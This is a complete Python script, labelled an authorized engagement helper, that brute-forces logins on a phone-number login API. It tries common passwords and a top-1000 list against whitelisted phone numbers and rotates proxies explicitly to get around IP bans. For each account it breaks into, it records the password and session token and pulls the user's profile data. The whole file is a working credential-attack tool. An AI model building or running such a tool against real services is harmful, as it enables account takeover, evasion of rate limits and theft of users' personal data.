#!/usr/bin/env python3
"""Authorized engagement helper: full whitelist login sweep.

Features that matter on a real target:
  * origin Host header (gateway that only accepts <IP>:<PORT>)
  * rotating proxies (bypass source-IP bans)
  * proxy benchmarking before the sweep (dead proxies stall the pool)
  * per-phone stop-at-hit
  * incremental hit persistence (kill-safe)
  * a custom high-frequency stage before the full password list

Usage:
  # benchmark proxies with one known phone (wrong password)
  python3 whitelist_full_sweep.py --base https://1.2.3.4:8088 --host 1.2.3.4:8088 \
      --setting setting.json --proxies raw.txt --benchmark 13800000000 --proxies-out fast.txt

  # high-frequency pass over every remaining whitelist phone
  python3 whitelist_full_sweep.py --base https://1.2.3.4:8088 --host 1.2.3.4:8088 \
      --setting setting.json --stage custom --proxies fast.txt --out hits.json

  # full top-1000 pass
  python3 whitelist_full_sweep.py --base https://1.2.3.4:8088 --host 1.2.3.4:8088 \
      --setting setting.json --stage full --passwords top1000.txt \
      --proxies fast.txt --out hits.json --threads 16
"""
import argparse
import concurrent.futures
import itertools
import json
import os
import sys
import threading
import time

import requests

requests.packages.urllib3.disable_warnings()

CUSTOM = [
    "666666", "123456", "12345678", "123123", "123321", "369369",
    "666888", "666999", "155155", "Aa123456", "aa123456", "111111",
    "000000", "888888", "999999", "5201314", "1314520", "woaini1314",
    "aini1314", "123456a", "a123456", "123456789", "q123456",
    "qq123456", "abc123", "asd123", "123qwe", "1qaz2wsx", "qwerty",
    "112233", "1234567", "1234567890", "147258", "258369", "159357",
    "753951", "456789", "987654321", "123654", "741852", "a123456789",
    "123456789a", "qq123456789", "woshishui", "woaini520", "520520",
    "1314521", "521521", "7758521", "584520", "1314520a", "123456abc",
    "abc123456", "z123456", "zxcvbnm", "asdfghjkl", "qazwsx",
    "1q2w3e4r", "1q2w3e", "q1w2e3r4", "1qazxsw2", "zaq12wsx", "password",
]


def load_json(path):
    with open(path, "rb") as f:
        return json.loads(f.read().decode("utf-8-sig"))


def whitelist_from(doc):
    data = doc.get("data", doc) if isinstance(doc, dict) else {}
    raw = data.get("login_white_list") or data.get("white_list") or ""
    return [x.strip() for x in str(raw).replace("\uff0c", ",").split(",") if x.strip()]


def load_hits(path):
    """Accept both {phone: row} and [row, ...] shapes."""
    try:
        doc = load_json(path)
    except Exception:
        return {}
    if isinstance(doc, dict):
        return {k: v for k, v in doc.items() if isinstance(v, dict)}
    out = {}
    for row in doc or []:
        if isinstance(row, dict) and row.get("phone"):
            out[row["phone"]] = row
    return out


def save_hits(path, hits):
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(hits, f, ensure_ascii=False, indent=1)
    os.replace(tmp, path)


def read_lines(path):
    with open(path, encoding="utf-8", errors="ignore") as f:
        return [x.strip() for x in f if x.strip()]


def benchmark(proxies, base, headers, phone, site, timeout, out_path):
    """One wrong-password login per proxy; keep the fast ones."""
    def one(px):
        started = time.time()
        try:
            r = requests.post(
                base + "/api/index/login",
                headers=headers,
                json={"phone": phone, "password": "bench_wrong_pw", "site": site},
                proxies={"http": px, "https": px},
                verify=False,
                timeout=timeout,
            )
            if r.status_code == 200:
                return (round(time.time() - started, 2), px)
        except Exception:
            return None
        return None

    workers = min(32, len(proxies)) or 1
    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as ex:
        rows = [x for x in ex.map(one, proxies) if x]
    rows.sort()
    for dt, px in rows:
        print(f"{dt:>6}s  {px}")
    with open(out_path, "w", encoding="utf-8") as f:
        f.write("\n".join(px for _, px in rows))
    print(f"usable={len(rows)}/{len(proxies)} -> {out_path}")
    return 0 if rows else 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="API base, e.g. https://1.2.3.4:8088")
    ap.add_argument("--host", default=None, help="Host header, usually <IP>:<PORT>")
    ap.add_argument("--setting", required=True, help="JSON containing login_white_list")
    ap.add_argument("--site", default="xx4")
    ap.add_argument("--stage", choices=["custom", "full"], default="custom")
    ap.add_argument("--passwords", default=None, help="password file for --stage full")
    ap.add_argument("--proxies", default=None, help="proxy URL per line")
    ap.add_argument("--proxies-out", default="fast.txt")
    ap.add_argument("--benchmark", metavar="PHONE", default=None,
                    help="benchmark proxies with this known phone and exit")
    ap.add_argument("--out", default="whitelist_hits.json")
    ap.add_argument("--threads", type=int, default=16)
    ap.add_argument("--timeout", type=float, default=5.0)
    ap.add_argument("--login-path", default="/api/index/login")
    ap.add_argument("--profile-path", default="/api/user/index")
    ap.add_argument("--profile2-path", default="/api/six/info")
    args = ap.parse_args()

    base = args.base.rstrip("/")
    headers = {"Host": args.host} if args.host else {}
    proxies = read_lines(args.proxies) if args.proxies else []

    if args.benchmark:
        if not proxies:
            print("--benchmark requires --proxies", file=sys.stderr)
            return 2
        return benchmark(proxies, base, headers, args.benchmark, args.site,
                         args.timeout, args.proxies_out)

    doc = load_json(args.setting)
    all_phones = whitelist_from(doc)
    hits = load_hits(args.out)
    todo = [p for p in all_phones if p not in hits]
    if not todo:
        print(f"nothing to do: all {len(all_phones)} phones already in {args.out}")
        return 0

    if args.stage == "custom":
        pws = CUSTOM
    else:
        if not args.passwords:
            print("--stage full requires --passwords", file=sys.stderr)
            return 2
        pws = [x for x in read_lines(args.passwords) if 6 <= len(x) <= 32]
    pws = list(dict.fromkeys(pws))

    print(f"phones={len(all_phones)} todo={len(todo)} passwords={len(pws)} "
          f"proxies={len(proxies)} threads={args.threads} stage={args.stage}", flush=True)

    lock = threading.Lock()
    rotation = itertools.count()
    done = [0]

    def next_proxy():
        if not proxies:
            return None
        with lock:
            return proxies[next(rotation) % len(proxies)]

    def post(path, body):
        px = next_proxy()
        kwargs = {"headers": headers, "verify": False, "timeout": args.timeout}
        if px:
            kwargs["proxies"] = {"http": px, "https": px}
        return requests.post(base + path, json=body, **kwargs)

    def one(phone):
        for pw in pws:
            for _ in range(2):
                try:
                    r = post(args.login_path,
                             {"phone": phone, "password": pw, "site": args.site})
                    body = json.loads(r.content.decode("utf-8-sig"))
                    token = (body.get("data") or {}).get("token")
                    if body.get("code") == 1 and token:
                        row = {"phone": phone, "password": pw, "token": token}
                        try:
                            pr = post(args.profile_path,
                                       {"token": token, "site": args.site})
                            row["profile"] = json.loads(
                                pr.content.decode("utf-8-sig")).get("data")
                        except Exception:
                            pass
                        try:
                            pr2 = post(args.profile2_path,
                                        {"token": token, "site": args.site})
                            row["six"] = json.loads(
                                pr2.content.decode("utf-8-sig")).get("data")
                        except Exception:
                            pass
                        with lock:
                            hits[phone] = row
                            save_hits(args.out, hits)
                            print("HIT", phone, pw, flush=True)
                        return
                    break
                except Exception:
                    continue
            with lock:
                done[0] += 1
                if done[0] % 500 == 0:
                    print(f"progress {done[0]} hits={len(hits)}", flush=True)

    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as ex:
        list(ex.map(one, todo))

    save_hits(args.out, hits)
    print(f"done hits={len(hits)} out={args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
